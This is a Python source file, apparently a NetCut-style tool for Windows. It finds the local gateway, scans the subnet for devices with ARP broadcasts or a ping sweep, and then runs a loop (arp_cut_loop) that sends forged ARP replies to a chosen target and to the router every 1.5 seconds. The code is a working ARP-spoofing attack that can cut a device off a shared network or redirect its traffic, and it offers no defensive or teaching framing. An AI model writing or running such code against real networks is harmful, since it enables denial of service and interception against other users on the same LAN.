import time
import socket
import threading
import subprocess

try:
    from scapy.all import ARP, Ether, srp, sendp, conf, get_working_ifaces
    SCAPY_IMPORTED = True
except Exception:
    SCAPY_IMPORTED = False

def get_network_info():
    gw_ip = None
    loc_ip = None
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        loc_ip = s.getsockname()[0]
        s.close()
    except Exception:
        pass

    try:
        out = subprocess.check_output("ipconfig", shell=True, creationflags=0x08000000).decode(errors="ignore")
        for line in out.splitlines():
            if "Default Gateway" in line and ":" in line:
                gw = line.split(":")[-1].strip()
                if gw and "." in gw:
                    gw_ip = gw
                    if loc_ip and gw.split(".")[:3] == loc_ip.split(".")[:3]:
                        break
    except Exception:
        pass
    return gw_ip, loc_ip

def find_matching_iface(local_ip):
    if not SCAPY_IMPORTED or not local_ip:
        return None
    try:
        for iface in get_working_ifaces():
            if getattr(iface, "ip", None) == local_ip:
                sock = conf.L2socket(iface=iface)
                sock.close()
                conf.iface = iface
                return iface
    except Exception:
        pass
    return None

def scan_devices(gateway_ip, active_iface, layer2_ready):
    prefix = ".".join(gateway_ip.split(".")[:3]) + "."
    devices = {}

    if layer2_ready and active_iface:
        try:
            ans, _ = srp(
                Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=prefix + "1/24"),
                iface=active_iface,
                timeout=2,
                verbose=0
            )
            for _, rcv in ans:
                devices[rcv.psrc] = rcv.hwsrc.upper()
        except Exception:
            pass

    if not devices:
        def ping_ip(target):
            subprocess.run(
                ["ping", "-n", "1", "-w", "200", target],
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
                creationflags=0x08000000
            )
        threads = [threading.Thread(target=ping_ip, args=(f"{prefix}{i}",)) for i in range(1, 255)]
        for t in threads:
            t.start()
        for t in threads:
            t.join()

        arp_out = subprocess.check_output("arp -a", shell=True, creationflags=0x08000000).decode(errors="ignore")
        for line in arp_out.splitlines():
            parts = line.split()
            if len(parts) >= 3 and parts[0].startswith(prefix) and "-" in parts[1]:
                ip = parts[0]
                mac = parts[1].replace("-", ":").upper()
                if mac != "FF:FF:FF:FF:FF:FF":
                    devices[ip] = mac

    results = []
    gateway_mac = None
    for ip in sorted(devices.keys(), key=lambda x: int(x.split(".")[-1])):
        mac = devices[ip]
        if ip == gateway_ip:
            gateway_mac = mac
            name = "Wi-Fi Router (Gateway)"
        else:
            try:
                name = socket.gethostbyaddr(ip)[0]
            except Exception:
                name = "Connected Device"
        results.append((ip, mac, name))
    return results, gateway_mac

def arp_cut_loop(target_ip, target_mac, gateway_ip, gateway_mac, active_iface, stop_event):
    pkt_to_target = Ether(dst=target_mac) / ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=gateway_ip)
    pkt_to_gateway = Ether(dst=gateway_mac) / ARP(op=2, pdst=gateway_ip, hwdst=gateway_mac, psrc=target_ip) if gateway_mac else None
    while not stop_event.is_set():
        try:
            sendp(pkt_to_target, iface=active_iface, verbose=0)
            if pkt_to_gateway:
                sendp(pkt_to_gateway, iface=active_iface, verbose=0)
        except Exception:
            pass
        time.sleep(1.5)
